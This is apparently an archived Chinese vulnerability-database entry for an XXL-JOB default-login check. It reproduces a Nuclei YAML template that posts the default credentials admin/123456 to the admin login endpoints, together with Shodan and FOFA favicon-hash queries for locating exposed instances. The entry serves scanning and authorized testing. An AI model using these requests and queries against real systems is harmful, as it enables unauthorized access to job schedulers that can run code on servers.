---
title: 'xxljob-default-login: XXL-JOB Default Login'
cve: ''
severity: 高危
type: ''
vendor: xuxueli
product: XXL-JOB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xxljob/xxljob-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Wmhabf1Tns1fa3dlVV27ISubQ0BITJSvPSHIN_Sy2yc9tYDRR95-fXNHeemR_Y_TJ6Kol668TBy37bQ0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xxljob/xxljob-default-login.yaml
- https://s4e.io/tools/xxl-job-default-login-scanner
- https://github.com/xuxueli/xxl-job
- https://www.xuxueli.com/xxl-job/
- https://blog.csdn.net/dsl59741/article/details/106686942
- https://www.cnblogs.com/gakblog/p/16358622.html
- https://juejin.cn/post/7099453370284376071
- https://ask.csdn.net/questions/9340406
- https://github.com/MY0723/goby-poc/blob/goby-poc/XXL_JOB_Default_Login.json
- https://github.com/projectdiscovery/nuclei-templates/issues/1512
---

# xxljob-default-login: XXL-JOB Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Wmhabf1Tns1fa3dlVV27ISubQ0BITJSvPSHIN_Sy2yc9tYDRR95-fXNHeemR_Y_TJ6Kol668TBy37bQ0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：XXL-JOB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

XXL-JOB default admin credentials were discovered.shodan: http.favicon.hash:1691956220fofa: icon_hash="1691956220"

## PoC

```yaml
id: xxljob-default-login

info:
  name: XXL-JOB Default Login
  author: pdteam,ritikchaddha
  severity: high
  description: XXL-JOB default admin credentials were discovered.
  reference:
    - https://github.com/xuxueli/xxl-job
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.favicon.hash:1691956220
    product: xxl-job
    vendor: xuxueli
    fofa-query: icon_hash=1691956220
  tags: default-login,xxljob,vuln

http:
  - raw:
      - |
        POST /xxl-job-admin/login HTTP/1.1
        Host:{{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        userName={{username}}&password={{password}}
      - |
        POST /login HTTP/1.1
        Host:{{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        userName={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - 123456
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"code":200'
          - '"msg"'
          - '"content"'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'
          - 'XXL_JOB_LOGIN_IDENTITY'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205890771846cad066977a909d1a02fc2f11cc427c2a4e8a706a34989911e8b94b0221008e510550e92c9da4c49095ff6e651558432f0dbc6231e969df4920cb7c113b0f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xxljob-default-login-xxl-job-default-login.yaml`](../../pocs/2025/2025_xxljob-default-login-xxl-job-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xxljob/xxljob-default-login.yaml
- https://s4e.io/tools/xxl-job-default-login-scanner
- https://github.com/xuxueli/xxl-job
- https://www.xuxueli.com/xxl-job/
- https://blog.csdn.net/dsl59741/article/details/106686942
- https://www.cnblogs.com/gakblog/p/16358622.html
- https://juejin.cn/post/7099453370284376071
- https://ask.csdn.net/questions/9340406
- https://github.com/MY0723/goby-poc/blob/goby-poc/XXL_JOB_Default_Login.json
- https://github.com/projectdiscovery/nuclei-templates/issues/1512
